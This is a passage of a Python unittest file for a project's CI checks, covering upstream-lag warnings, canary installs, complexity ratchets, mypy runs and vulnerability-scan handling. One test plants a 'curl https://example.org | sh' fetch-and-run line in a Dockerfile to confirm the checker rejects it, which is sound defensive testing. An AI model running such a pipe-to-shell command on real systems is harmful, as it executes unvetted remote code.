    def test_a_network_or_api_error_is_a_warning_not_a_lag_alarm(self):
        for answer in (OSError("HTTP Error 503"), ValueError("not JSON"), {"message": "API rate limit exceeded"}):
            with self.subTest(answer=answer):
                code, out, _ = self.run_cmd(answer)
                self.assertEqual(code, 0, out)
                self.assertIn("::warning title=upstream lag::could not check upstream", out)

    def test_a_pin_that_left_upstream_main_is_a_warning(self):
        code, out, _ = self.run_cmd(self.compare(ahead=0, behind=3, status="behind"))
        self.assertEqual(code, 0, out)
        self.assertIn("GARMIN_MCP_REF is not on upstream main", out)

    def test_a_newer_garminconnect_is_a_warning_only(self):
        code, out, _ = self.run_cmd(self.compare(ahead=0), pypi={"info": {"version": "9.9.9"}})
        self.assertEqual(code, 0, out)
        self.assertIn("::warning title=upstream lag::garminconnect 9.9.9 is on PyPI; constraints.txt pins", out)
        code, out, _ = self.run_cmd(self.compare(ahead=0), pypi=OSError("offline"))
        self.assertEqual(code, 0, out)
        self.assertIn("could not compare garminconnect with PyPI", out)
        self.assertEqual(self.cc.garminconnect_lag("0.3.21", {"info": {"version": "0.3.21"}}), [])

    def test_ci_runs_it_weekly_and_on_demand_only_with_read_access(self):
        with open(os.path.join(ROOT, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            text = f.read()
        job = text[text.index("\n  upstream-lag:\n") :]  # the last job of the file
        self.assertIn("if: github.event_name == 'schedule' || github.event_name == 'workflow_dispatch'", job)
        self.assertIn("permissions:\n      contents: read\n", job)
        self.assertIn("timeout-minutes: 5", job)
        self.assertIn("python -B scripts/ci-checks.py upstream-lag", job)
        self.assertIn("GITHUB_TOKEN: ${{ github.token }}", job)


class Canary(unittest.TestCase):
    """canary-install and canary-selfcheck: canned GitHub and PyPI answers, no pip run and no request."""

    SHA = "c" * 40

    def setUp(self):
        self.cc = load()
        with open(os.path.join(ROOT, "Dockerfile"), encoding="utf-8") as f:
            self.dockerfile = f.read()

    def run_install(self, head=None, pypi=None, dry_run=True, returncode=0):
        def fetch(url, token=""):
            answer = (
                (head or {"sha": self.SHA})
                if urllib.parse.urlsplit(url).hostname == "api.github.com"
                else (pypi or {"info": {"version": "9.9.9"}})
            )
            if isinstance(answer, Exception):
                raise answer
            return answer

        with tempfile.TemporaryDirectory() as tmp:
            summary = os.path.join(tmp, "summary.md")
            out = io.StringIO()
            with (
                mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": summary}),
                mock.patch.object(self.cc.subprocess, "run", return_value=mock.Mock(returncode=returncode)) as run,
                mock.patch.object(self.cc, "pip_output", return_value=["garmin-mcp 0.1.0 has requirement x"]),
                redirect_stdout(out),
            ):
                code = self.cc.cmd_canary_install(mock.Mock(dry_run=dry_run), fetch=fetch)
            written = ""
            if os.path.exists(summary):
                with open(summary, encoding="utf-8") as f:
                    written = f.read()
        return code, out.getvalue(), written, run

    def test_the_steps_swap_only_upstream_and_add_the_newest_garminconnect(self):
        steps = self.cc.dockerfile_installs(self.dockerfile)
        canary = self.cc.canary_steps(steps, self.SHA, "9.9.9")
        self.assertEqual(len(canary), len(steps) + 1)
        changed = [i for i, (a, b) in enumerate(zip(steps, canary)) if a != b]
        self.assertEqual(len(changed), 1)
        words = canary[changed[0]][0]
        self.assertIn(f"garmin-mcp @ https://github.com/Taxuspt/garmin_mcp/archive/{self.SHA}.tar.gz", words)
        self.assertFalse([w for w in words if "#sha256=" in w])
        self.assertIn("--no-deps", words)
        # Last, from the index and with what it needs: never under PIP_NO_INDEX.
        self.assertEqual(canary[-1], (["install", "garminconnect==9.9.9"], {}))

    def test_the_upstream_step_drops_require_hashes_with_its_hash(self):
        # A Dockerfile that says --require-hashes on the upstream install: pip would refuse the URL without its
        # #sha256=, so the canary's upstream step goes without the flag; every other step keeps it.
        steps = [
            (["install", "--require-hashes", "--no-deps", "-r", "build.txt"], {}),
            (
                [
                    "install",
                    "--require-hashes",
                    "--no-deps",
                    f"garmin-mcp @ https://x/archive/{'a' * 40}.tar.gz#sha256=ab",
                ],
                {},
            ),
            (["install", "-c", "constraints.txt", "--require-hashes", "garminconnect==1.0"], {"PIP_NO_INDEX": "1"}),
        ]
        canary = self.cc.canary_steps(steps, self.SHA, "9.9.9")
        self.assertEqual(
            canary[1][0],
            ["install", "--no-deps", f"garmin-mcp @ https://github.com/Taxuspt/garmin_mcp/archive/{self.SHA}.tar.gz"],
        )
        self.assertEqual([canary[0], canary[2]], [steps[0], steps[2]])

    def test_a_dry_run_names_both_versions_and_runs_no_pip(self):
        code, out, summary, run = self.run_install()
        self.assertEqual(code, 0, out)
        run.assert_not_called()
        self.assertIn(f"upstream garmin_mcp main at {'c' * 12} (the image pins", out)
        self.assertIn("garminconnect 9.9.9 from PyPI (constraints.txt pins", out)
        self.assertIn("garminconnect==9.9.9", out)
        self.assertIn("## Canary", summary)
        self.assertIn("garminconnect 9.9.9", summary)

    def test_the_pins_own_versions_are_named_as_such(self):
        ref = self.cc.dockerfile_ref(self.dockerfile)
        pin = self.cc.constraints()["garminconnect"]
        code, out, _, _ = self.run_install(head={"sha": ref}, pypi={"info": {"version": pin}})
        self.assertEqual(code, 0, out)
        self.assertIn("(the image's own GARMIN_MCP_REF)", out)
        self.assertIn("(constraints.txt's own pin)", out)

    def test_a_bad_answer_or_no_network_fails_before_any_install(self):
        for head, pypi, want in (
            ({"message": "Not Found"}, None, "has no commit id"),
            (None, {"info": {"version": "9.9.9rc1"}}, "no plain release number"),
            (None, {"info": {}}, "no plain release number"),
            (OSError("offline"), None, "run it again later"),
        ):
            with self.subTest(want=want):
                code, out, _, run = self.run_install(head=head, pypi=pypi, dry_run=False)
                self.assertEqual(code, 1, out)
                self.assertIn(want, out)
                run.assert_not_called()

    def test_each_step_runs_in_this_python_and_pip_check_only_reports(self):
        code, out, _, run = self.run_install(dry_run=False)
        self.assertEqual(code, 0, out)
        self.assertEqual(run.call_count, len(self.cc.dockerfile_installs(self.dockerfile)) + 1)
        for call in run.call_args_list:
            self.assertEqual(call.args[0][:3], [self.cc.sys.executable, "-m", "pip"])
        self.assertIn("canary-install: pip check: garmin-mcp 0.1.0 has requirement x", out)
        self.assertIn("canary-install: PASS", out)

    def test_a_failed_pip_step_stops_the_run(self):
        code, out, _, run = self.run_install(dry_run=False, returncode=1)
        self.assertEqual(code, 1, out)
        self.assertEqual(run.call_count, 1)
        self.assertIn("pip install failed", out)
        self.assertNotIn("pip check:", out)

    def test_the_selfchecks_are_the_dockerfiles_with_this_checkouts_ext(self):
        ext = os.path.join(self.cc.ROOT, "ext")
        pth, checks = self.cc.dockerfile_selfchecks(self.dockerfile)
        self.assertIn(f"sys.path.insert(0, '{ext}')", pth)
        self.assertIn("mcp2_compat.register_finder()", pth)
        self.assertNotIn("/opt/garmin-ext", pth + repr(checks))
        codes = [argv[2] for argv in checks if argv[1:2] == ["-c"]]
        self.assertTrue(codes)
        for c in codes:
            self.assertIn(f"sys.path.insert(0, '{ext}')", c)
        # The hooks and the selfchecks the image runs, without the HISTORY=1 ones.
        joined = "\n".join(codes)
        for want in ("launch.patch()", "key_mode.selfcheck()", "garmin_guard.install_refresh_lock", "retry_attempts"):
            self.assertIn(want, joined)
        self.assertNotIn("plan_tools.selfcheck()", joined)
        scripts = [argv for argv in checks if argv[1:2] != ["-c"]]
        self.assertEqual([os.path.basename(a[0]) for a in scripts], ["garmin-mcp-auth"])
        self.assertEqual(scripts[0][1:], ["--help"])

    def test_an_unknown_selfcheck_command_fails(self):
        changed = self.dockerfile.replace("&& garmin-mcp-auth --help", "&& curl https://example.org | sh")
        self.assertNotEqual(changed, self.dockerfile)
        with self.assertRaisesRegex(ValueError, "does not know"):
            self.cc.dockerfile_selfchecks(changed)
        with self.assertRaisesRegex(ValueError, "exactly one RUN"):
            self.cc.dockerfile_selfchecks(self.dockerfile.replace("garmin_mcp2_compat.pth", "other.pth"))

    def test_selfcheck_refuses_a_python_that_is_not_a_venv(self):
        out = io.StringIO()
        with mock.patch.object(self.cc.sys, "base_prefix", self.cc.sys.prefix), redirect_stdout(out):
            self.assertEqual(self.cc.cmd_canary_selfcheck(mock.Mock()), 1)
        self.assertIn("throwaway venv", out.getvalue())

    def test_selfcheck_writes_the_pth_file_for_the_checks_only(self):
        seen = []
        with tempfile.TemporaryDirectory() as site:
            pth = os.path.join(site, "garmin_mcp2_compat.pth")

            def run(argv, cwd=None, check=False, stdout=None):
                seen.append((argv, os.path.exists(pth), cwd, stdout))
                return mock.Mock(returncode=3 if "garmin-mcp-auth" in argv[0] else 0)

            out = io.StringIO()
            with (
                mock.patch.object(self.cc.sys, "base_prefix", "/not/this/venv"),
                mock.patch.object(self.cc.sysconfig, "get_paths", return_value={"purelib": site}),
                mock.patch.object(self.cc.subprocess, "run", side_effect=run),
                redirect_stdout(out),
            ):
                code = self.cc.cmd_canary_selfcheck(mock.Mock())
            self.assertFalse(os.path.exists(pth))  # removed again, also after a failed check
        self.assertEqual(code, 1, out.getvalue())
        self.assertIn("exit status 3: garmin-mcp-auth --help", out.getvalue())
        self.assertTrue(seen)
        self.assertTrue(all(present for _argv, present, _cwd, _stdout in seen))
        self.assertFalse([cwd for _argv, _p, cwd, _s in seen if cwd is None or cwd.startswith(self.cc.ROOT)])
        quiet = [argv for argv, _p, _cwd, stdout in seen if stdout is self.cc.subprocess.DEVNULL]
        self.assertEqual([os.path.basename(a[0]) for a in quiet], ["garmin-mcp-auth"])

    def test_the_workflow_runs_weekly_and_by_hand_reads_only_and_publishes_nothing(self):
        with open(os.path.join(ROOT, ".github", "workflows", "canary.yml"), encoding="utf-8") as f:
            text = f.read()
        with open(os.path.join(ROOT, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            ci = f.read()
        code = "\n".join(line for line in text.splitlines() if not line.lstrip().startswith("#"))
        on = code[code.index("\non:\n") : code.index("\npermissions:\n")]
        self.assertEqual(re.findall(r"(?m)^  (\w+):", on), ["workflow_dispatch", "schedule"])
        self.assertRegex(code, r"(?m)^permissions:\n  contents: read\n\n")
        self.assertIn("    permissions:\n      contents: read\n", code)
        for banned in ("write", "secrets.", "pull_request", "push:", "gh ", "upload-artifact", "cache:"):
            with self.subTest(banned=banned):
                self.assertNotIn(banned, code)
        self.assertEqual(code.count("actions/checkout@"), code.count("persist-credentials: false"))
        self.assertIn("timeout-minutes:", code)
        for use in re.findall(r"(?m)^\s+(?:- )?uses: (.+)$", code):
            with self.subTest(uses=use):
                self.assertRegex(use, r"^[\w.-]+/[\w.-]+@[0-9a-f]{40} # v\d+(\.\d+)*$")
                self.assertIn(use, ci)  # the same pin as ci.yml
        self.assertEqual(
            re.findall(r'(?m)^  FULL_PYTHON: "(\S+)"', code), re.findall(r'(?m)^  FULL_PYTHON: "(\S+)"', ci)
        )
        # The steps, in order: a venv of its own, the image's self-checks, then the full leg's tests.
        order = [
            'python -m venv "$RUNNER_TEMP/venv-canary"',
            '"$RUNNER_TEMP/venv-canary/bin/python" -B scripts/ci-checks.py canary-install',
            "-r config/requirements-test.txt",
            '"$RUNNER_TEMP/venv-canary/bin/python" -B scripts/ci-checks.py canary-selfcheck',
            '"$RUNNER_TEMP/venv-canary/bin/python" -B scripts/ci-unittest.py',
        ]
        self.assertEqual([code.index(s) for s in order], sorted(code.index(s) for s in order))
        self.assertIn('REQUIRE_UPSTREAM: "1"', code)
        self.assertEqual(code.count("GITHUB_TOKEN: ${{ github.token }}"), 1)


class Complexity(unittest.TestCase):
    """The size ratchet: every file ruff.toml lets over its size limits is held to its own recorded values."""

    def setUp(self):
        self.cc = load()
        self.exempt = {"ext/a.py": ["C901", "PLR0915"], "ext/b.py": ["C901"]}
        self.recorded = {"ext/a.py": {"C901": 40, "PLR0915": 120}, "ext/b.py": {"C901": 30}}
        self.limits = {"C901": 25, "PLR0915": 80}

    def problems(self, measured, exempt=None, recorded=None, ceiling=None, ceiling_exempt=frozenset()):
        # No ceiling unless a test gives one: these tests are about each file's own record.
        return self.cc.ratchet_problems(
            exempt or self.exempt,
            self.recorded if recorded is None else recorded,
            measured,
            self.limits,
            {} if ceiling is None else ceiling,
            ceiling_exempt,
        )

    def test_a_file_at_its_recorded_values_passes(self):
        self.assertEqual(
            self.problems({"ext/a.py": {"C901": 40, "PLR0915": 120}, "ext/b.py": {"C901": 30, "PLR0915": 9}}), ([], [])
        )

    def test_a_listed_file_that_grew_fails_though_it_is_under_the_global_ceiling(self):
        # The repository's ceiling (its largest, far above) would pass this: 31 against a recorded 30.
        problems, notes = self.problems({"ext/a.py": {"C901": 40, "PLR0915": 121}, "ext/b.py": {"C901": 31}})
        self.assertEqual(len(problems), 2, problems)
        self.assertIn("ext/a.py: PLR0915 121, recorded 120: its largest function grew", problems[0])
        self.assertIn("ext/b.py: C901 31, recorded 30", problems[1])
        self.assertEqual(notes, [])

    def test_a_file_that_shrank_is_a_note_to_lower_the_record_or_leave_the_list(self):
        problems, notes = self.problems({"ext/a.py": {"C901": 39, "PLR0915": 80}, "ext/b.py": {"C901": 30}})
        self.assertEqual(problems, [])
        self.assertEqual(len(notes), 2, notes)
        self.assertIn("ext/a.py: C901 39, recorded 40: lower the record", notes[0])
        self.assertIn("ext/a.py: PLR0915 80 fits ruff.toml's limit (80): take the rule off", notes[1])

    def test_the_table_and_ruff_tomls_list_must_agree(self):
        measured = {"ext/a.py": {"C901": 40, "PLR0915": 120}, "ext/b.py": {"C901": 30}, "ext/c.py": {"C901": 50}}
        for exempt, recorded, want in (
            (
                dict(self.exempt, **{"ext/c.py": ["C901"]}),
                self.recorded,
                "ext/c.py: ruff.toml lifts C901 for it, but ruff-ratchet.json records nothing",
            ),
            (
                self.exempt,
                dict(self.recorded, **{"ext/c.py": {"C901": 50}}),
                "ext/c.py: ruff.toml lifts no size rule for it, but ruff-ratchet.json records C901",
            ),
            (
                self.exempt,
                dict(self.recorded, **{"ext/b.py": {"C901": 30, "PLR0915": 99}}),
                "ext/b.py: ruff.toml lifts C901 for it, but ruff-ratchet.json records C901, PLR0915",
            ),
            (self.exempt, dict(self.recorded, **{"ext/b.py": 30}), "ext/b.py:"),
        ):
            with self.subTest(want=want):
                (problem,) = self.problems(measured, exempt, recorded)[0]
                self.assertIn(want, problem)

    def test_a_listed_file_ruff_did_not_measure_and_a_record_that_is_no_number_fail(self):
        (problem,) = self.problems({"ext/a.py": {"C901": 40, "PLR0915": 120}})[0]
        self.assertIn("ext/b.py: ruff measured no C901 value", problem)
        for bad in ("30", None, True, 30.5):
            with self.subTest(bad=bad):
                (problem,) = self.problems(
                    {"ext/a.py": {"C901": 40, "PLR0915": 120}, "ext/b.py": {"C901": 30}},
                    recorded=dict(self.recorded, **{"ext/b.py": {"C901": bad}}),
                )[0]
                self.assertIn("ext/b.py: C901 30, recorded", problem)

    def test_a_value_over_the_ceiling_fails_unless_the_pair_is_exempt(self):
        measured = {"ext/a.py": {"C901": 40, "PLR0915": 120}, "ext/b.py": {"C901": 30}}
        problems, notes = self.problems(measured, ceiling={"C901": 35, "PLR0915": 120})
        self.assertEqual(len(problems), 1, problems)
        self.assertIn("ext/a.py: C901 40 is over the repository's ceiling (35, SIZE_CEILING", problems[0])
        self.assertEqual(notes, [])
        # A record raised over the ceiling fails too, though the function is under it today.
        (problem,), _ = self.problems(
            {"ext/a.py": {"C901": 30, "PLR0915": 120}, "ext/b.py": {"C901": 30}},
            recorded=dict(self.recorded, **{"ext/a.py": {"C901": 50, "PLR0915": 120}}),
            ceiling={"C901": 40, "PLR0915": 120},
        )
        self.assertIn("ext/a.py: C901 50 is over the repository's ceiling (40", problem)
        self.assertEqual(
            self.problems(
                measured, ceiling={"C901": 35, "PLR0915": 120}, ceiling_exempt=frozenset({("ext/a.py", "C901")})
            )[0],
            [],
        )

    def test_the_largest_value_under_the_ceiling_is_a_note_to_lower_it(self):
        measured = {"ext/a.py": {"C901": 40, "PLR0915": 120}, "ext/b.py": {"C901": 30}}
        problems, notes = self.problems(measured, ceiling={"C901": 45, "PLR0915": 120})
        self.assertEqual(problems, [])
        self.assertEqual(
            notes,
            ["the largest C901 is 40, under the ceiling (45): lower SIZE_CEILING's C901 to 40 in scripts/ci-checks.py"],
        )
        # An exempt pair does not count as the largest: b's 30 is.
        problems, notes = self.problems(
            measured, ceiling={"C901": 45, "PLR0915": 120}, ceiling_exempt=frozenset({("ext/a.py", "C901")})
        )
        self.assertEqual(problems, [])
        self.assertIn("lower SIZE_CEILING's C901 to 30", notes[0])

    def test_reading_ruff_toml_and_ruffs_output(self):
        toml = (
            "[lint.mccabe]\nmax-complexity = 25\n\n[lint.pylint]\nmax-statements = 80\n\n[lint.per-file-ignores]\n"
            '"ext/tests/*.py" = ["E402", "C901"]\n"ext/a.py" = ["C901", "PLR0915"]            # 70 / 227\n'
            '"ext/t.py" = ["E402", "E741", "PLR0915"]\n"lab/x.ipynb" = ["E402"]\n# "ext/no.py" = ["C901"]\n'
            '\n[other]\n"ext/after.py" = ["C901"]\n'
        )
        self.assertEqual(self.cc.size_exempt(toml), {"ext/a.py": ["C901", "PLR0915"], "ext/t.py": ["PLR0915"]})
        self.assertEqual(self.cc.size_limits(toml), {"C901": 25, "PLR0915": 80})
        out = json.dumps(
            [
                {
                    "code": "C901",
                    "message": "`f` is too complex (6 > 0)",
                    "filename": os.path.join(ROOT, "ext", "a.py"),
                },
                {
                    "code": "C901",
                    "message": "`g` is too complex (41 > 0)",
                    "filename": os.path.join(ROOT, "ext", "a.py"),
                },
                {
                    "code": "PLR0915",
                    "message": "Too many statements (120 > 0)",
                    "filename": os.path.join(ROOT, "ext", "a.py"),
                },
                {
                    "code": "PLR0915",
                    "message": "Too many statements (7 > 0)",
                    "filename": os.path.join(ROOT, "ext", "a.py"),
                },
                {"code": "E999", "message": "SyntaxError (9 > 0)", "filename": os.path.join(ROOT, "ext", "b.py")},
                {"code": "C901", "message": "no number", "filename": os.path.join(ROOT, "ext", "b.py")},
            ]
        )
        self.assertEqual(self.cc.size_measured(out, ROOT), {"ext/a.py": {"C901": 41, "PLR0915": 120}})

    def test_the_checked_in_table_covers_exactly_the_files_ruff_toml_lists(self):
        with open(os.path.join(ROOT, "ruff.toml"), encoding="utf-8") as f:
            exempt = self.cc.size_exempt(f.read())
        with open(os.path.join(ROOT, "ruff-ratchet.json"), encoding="utf-8") as f:
            recorded = json.load(f)
        self.assertGreater(len(exempt), 10)
        self.assertEqual({rel: sorted(rules) for rel, rules in recorded.items()}, exempt)
        ceiling = self.cc.SIZE_CEILING
        self.assertEqual(self.cc.CEILING_EXEMPT, {("ext/tests/test_deep_engine_matrix.py", "C901")})
        self.assertFalse(os.path.exists(os.path.join(ROOT, "ruff-ceiling.toml")))
        for rel, rules in recorded.items():
            self.assertTrue(os.path.isfile(os.path.join(ROOT, rel)), rel)
            for rule, value in rules.items():
                with self.subTest(file=rel, rule=rule):
                    self.assertIs(type(value), int)
                    # Over ruff.toml's limit (or it would not be listed) and, but for the pair CEILING_EXEMPT
                    # leaves out, within the repository's ceiling.
                    self.assertGreater(value, {"C901": 25, "PLR0915": 80}[rule])
                    if (rel, rule) not in self.cc.CEILING_EXEMPT:
                        self.assertLessEqual(value, ceiling[rule])
        # The ceiling is the largest recorded value, not above it (the check notes when it is).
        for rule, top in ceiling.items():
            with self.subTest(ceiling=rule):
                self.assertEqual(
                    top,
                    max(
                        v[rule]
                        for rel, v in recorded.items()
                        if rule in v and (rel, rule) not in self.cc.CEILING_EXEMPT
                    ),
                )

    def test_ci_and_the_local_run_both_run_the_ratchet(self):
        with open(os.path.join(ROOT, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            self.assertIn("        run: python -B scripts/ci-checks.py complexity\n", f.read())
        with open(os.path.join(ROOT, "scripts", "ci-local.sh"), encoding="utf-8") as f:
            local = f.read()
        self.assertEqual(local.count("-B scripts/ci-checks.py complexity"), 2)
        self.assertIn('skip ruff-ratchet "no ruff (run --setup)"', local)

    def test_ci_and_the_local_run_both_check_the_format_and_the_notebooks_stay_out(self):
        with open(os.path.join(ROOT, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            self.assertIn("        run: ruff format --check --no-cache --output-format github .\n", f.read())
        with open(os.path.join(ROOT, "scripts", "ci-local.sh"), encoding="utf-8") as f:
            local = f.read()
        self.assertEqual(local.count(" format --check --no-cache .\n"), 2)
        self.assertIn('skip ruff-format "no ruff (run --setup)"', local)
        # make_run2_notebook.py --check compares lab_run2.ipynb byte for byte: the formatter must not touch it.
        with open(os.path.join(ROOT, "ruff.toml"), encoding="utf-8") as f:
            found = re.search(r"(?ms)^\[format\]$.*?^exclude = \[([^\]]*)\]$", f.read())
        self.assertIsNotNone(found)
        self.assertIn('"*.ipynb"', found.group(1))

    def test_without_ruff_the_command_fails_and_says_so(self):
        r = subprocess.run(
            [
                shutil.which("python3") or "python3",
                "-B",
                os.path.join(ROOT, "scripts", "ci-checks.py"),
                "complexity",
                "--ruff",
                os.path.join(ROOT, "no-such-ruff"),
            ],
            capture_output=True,
            text=True,
            env=dict(os.environ, RUFF=""),
        )
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("complexity: FAIL", r.stdout)
        self.assertNotIn("Traceback", r.stderr)


class MypyLoose(unittest.TestCase):
    """mypy-loose: the complement of mypy.ini's strict list, over ext, evals and lab (tests left out)."""

    def setUp(self):
        self.cc = load()

    def test_the_strict_list_is_read_from_mypy_ini(self):
        ini = "[mypy]\npython_version = 3.10\nfiles =\n    ext/a.py,\n    ext/b.py\nstrict = True\n"
        self.assertEqual(self.cc.mypy_strict_files(ini), ["ext/a.py", "ext/b.py"])
        self.assertEqual(self.cc.mypy_strict_files("[mypy]\nfiles = ext/a.py, ext/c.py\n"), ["ext/a.py", "ext/c.py"])
        self.assertEqual(self.cc.mypy_strict_files("[mypy]\nstrict = True\n"), [])

    def test_the_loose_config_takes_mypy_ini_s_python_version(self):
        config = self.cc.mypy_loose_config("[mypy]\npython_version = 3.11\nfiles = ext/a.py\n")
        self.assertIn("\npython_version = 3.11\n", config)
        self.assertIn("\ncheck_untyped_defs = True\n", config)
        with open(os.path.join(ROOT, "mypy.ini"), encoding="utf-8") as f:
            self.assertIn("\npython_version = 3.10\n", self.cc.mypy_loose_config(f.read()))
        with self.assertRaises(ValueError):
            self.cc.mypy_loose_config("[mypy]\nfiles = ext/a.py\n")

    def test_the_loose_list_is_the_complement_without_tests(self):
        tracked = [
            "ext/a.py",
            "ext/b.py",
            "ext/tests/test_a.py",
            "ext/tests/fakes.py",
            "ext/tests/fixtures/x.json",
            "ext/README.md",
            "evals/runner.py",
            "evals/tests/fakes.py",
            "evals/tests/test_cases.py",
            "evals/grading/judge.py",
            "lab/reward.py",
            "lab/test_reward.py",
            "lab/cloud/common.py",
            "lab/testsets/check_testset.py",
            "scripts/ci-checks.py",
            "scripts/tests/test_ci_checks.py",
            "setup.py",
        ]
        self.assertEqual(
            self.cc.mypy_loose_files(tracked, ["ext/a.py"]),
            [
                "evals/grading/judge.py",
                "evals/runner.py",
                "ext/b.py",
                "lab/cloud/common.py",
                "lab/reward.py",
                "lab/testsets/check_testset.py",
            ],
        )

    def test_every_ext_module_is_checked_by_exactly_one_pass(self):
        with open(os.path.join(ROOT, "mypy.ini"), encoding="utf-8") as f:
            strict = self.cc.mypy_strict_files(f.read())
        tracked = self.cc.git_files()
        loose = self.cc.mypy_loose_files(tracked, strict)
        self.assertFalse(set(strict) & set(loose))
        for rel in strict:
            with self.subTest(strict=rel):
                self.assertIn(rel, tracked)
        # The modules of ext/: not the tests in ext/tests/ (test_*.py or a helper of theirs).
        modules = {
            rel
            for rel in tracked
            if rel.startswith("ext/")
            and rel.endswith(".py")
            and not rel.startswith("ext/tests/")
            and not os.path.basename(rel).startswith("test_")
        }
        self.assertTrue(modules)
        self.assertEqual(modules, (set(strict) | set(loose)) & modules)

    def test_ci_and_the_local_run_both_run_the_loose_pass(self):
        with open(os.path.join(ROOT, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            self.assertRegex(f.read(), r"\n        run: python -B scripts/ci-checks\.py mypy-loose(?: --report)?\n")
        with open(os.path.join(ROOT, "scripts", "ci-local.sh"), encoding="utf-8") as f:
            local = f.read()
        self.assertEqual(local.count("-B scripts/ci-checks.py mypy-loose"), 1)
        self.assertIn('skip mypy-loose "no mypy in the tools venv (run --setup)"', local)

    def run_with(self, mypy, *extra):
        return subprocess.run(
            [
                shutil.which("python3") or "python3",
                "-B",
                os.path.join(ROOT, "scripts", "ci-checks.py"),
                "mypy-loose",
                "--mypy",
                mypy,
                *extra,
            ],
            capture_output=True,
            text=True,
            env=dict(os.environ, MYPY=""),
        )

    def stub(self, body):
        tmp = tempfile.mkdtemp(prefix="ci-checks-mypy-")
        self.addCleanup(shutil.rmtree, tmp)
        path = os.path.join(tmp, "mypy")
        with open(path, "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\n" + body)
        os.chmod(path, 0o755)
        return path

    def test_without_mypy_the_command_fails_and_says_so(self):
        r = self.run_with(os.path.join(ROOT, "no-such-mypy"))
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("mypy-loose: FAIL", r.stdout)
        self.assertNotIn("Traceback", r.stderr)

    @unittest.skipIf(os.name == "nt", "a /bin/sh stub")
    def test_an_error_fails_and_report_mode_only_prints_it(self):
        mypy = self.stub('echo "ext/x.py:1: error: Bad  [misc]"; echo "Found 1 error in 1 file"; exit 1\n')
        r = self.run_with(mypy)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("ext/x.py:1: error: Bad  [misc]", r.stdout)
        self.assertIn("mypy-loose: FAIL", r.stdout)
        r = self.run_with(mypy, "--report")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("mypy-loose: PASS", r.stdout)

    @unittest.skipIf(os.name == "nt", "a /bin/sh stub")
    def test_the_stub_gets_the_loose_config_and_the_files(self):
        # The stub answers in mypy's note format, which the command prints.
        mypy = self.stub(
            '[ "$1" = --config-file ] && grep -qx "check_untyped_defs = True" "$2" '
            '&& grep -qx "no_site_packages = True" "$2" && echo "x.py:1: note: LOOSE CONFIG"\n'
            'shift 2; for f in "$@"; do echo "x.py:1: note: FILE $f"; done; exit 0\n'
        )
        r = self.run_with(mypy)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("note: LOOSE CONFIG", r.stdout)
        self.assertIn("note: FILE ext/launch.py\n", r.stdout)
        self.assertIn("note: FILE evals/runner.py\n", r.stdout)
        self.assertNotIn("note: FILE ext/plan_engine.py\n", r.stdout)  # strict
        self.assertNotIn("note: FILE ext/tests/", r.stdout)
        self.assertIn("mypy-loose: PASS", r.stdout)

    @unittest.skipIf(os.name == "nt", "a /bin/sh stub")
    def test_a_crash_is_no_pass(self):
        r = self.run_with(self.stub('echo "mypy: can\'t read file" >&2; exit 2\n'))
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("mypy did not answer as expected", r.stdout)


def grype_match(
    vid, severity="High", state="fixed", versions=("2.0",), related=(), name="pkg", version="1.0", kind="deb"
):
    return {
        "vulnerability": {"id": vid, "severity": severity, "fix": {"state": state, "versions": list(versions)}},
        "relatedVulnerabilities": [{"id": r} for r in related],
        "artifact": {"name": name, "version": version, "type": kind},
    }


class ImageScan(unittest.TestCase):
    """image-scan: grype's reports fail on a fixable High or Critical, unless a dated exception names it."""

    def setUp(self):
        self.cc = load()
        self.tmp = tempfile.mkdtemp(prefix="ci-image-scan-")
        self.addCleanup(shutil.rmtree, self.tmp)
        self.today = dt.date.today()

    def report(self, matches, name="r.json"):
        path = os.path.join(self.tmp, name)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(
                {
                    "matches": matches,
                    "descriptor": {"name": "grype", "version": "0.122.1"},
                    "source": {"type": "image"},
                },
                f,
            )
        return path

    def day(self, days):
        return (self.today + dt.timedelta(days=days)).isoformat()

    def scan(self, *paths, ignores=(), summary=None):
        out = io.StringIO()
        env = {k: v for k, v in os.environ.items() if k != "GITHUB_STEP_SUMMARY"}
        if summary:
            env["GITHUB_STEP_SUMMARY"] = summary
        with (
            mock.patch.object(self.cc, "IMAGE_SCAN_IGNORES", ignores),
            mock.patch.dict(os.environ, env, clear=True),
            mock.patch.object(self.cc.sys, "argv", ["ci-checks.py", "image-scan", *paths]),
            redirect_stdout(out),
        ):
            code = self.cc.main()
        return code, out.getvalue()

    def test_the_repository_exceptions_are_dated_within_the_window(self):
        reasons, problems = self.cc.image_scan_exceptions(self.today)
        self.assertEqual(problems, [])
        for vuln, review_by, reason in self.cc.IMAGE_SCAN_IGNORES:
            with self.subTest(vuln=vuln):
                self.assertTrue(reason.strip())
                self.assertRegex(review_by, r"^\d{4}-\d{2}-\d{2}$")

    def test_a_fixable_high_or_critical_fails(self):
        for severity in ("High", "Critical"):
            with self.subTest(severity=severity):
                code, out = self.scan(self.report([grype_match("CVE-0000-1", severity)]))
                self.assertEqual(code, 1, out)
                self.assertIn(f"known fixable vulnerability: pkg 1.0 (deb): CVE-0000-1 {severity}; fixed in 2.0", out)

    def test_an_unfixed_high_passes_and_is_listed(self):
        for state in ("not-fixed", "wont-fix", "unknown"):
            with self.subTest(state=state):
                code, out = self.scan(self.report([grype_match("CVE-0000-2", "High", state, versions=())]))
                self.assertEqual(code, 0, out)
                self.assertIn("no fix yet (information): pkg 1.0 (deb): CVE-0000-2 High; fixed in no release yet", out)

    def test_a_fixable_medium_passes_and_is_counted(self):
        code, out = self.scan(self.report([grype_match("CVE-0000-3", "Medium")]))
        self.assertEqual(code, 0, out)
        self.assertIn("Medium 1/0", out)

    def test_an_exception_by_its_id_or_a_related_id_passes(self):
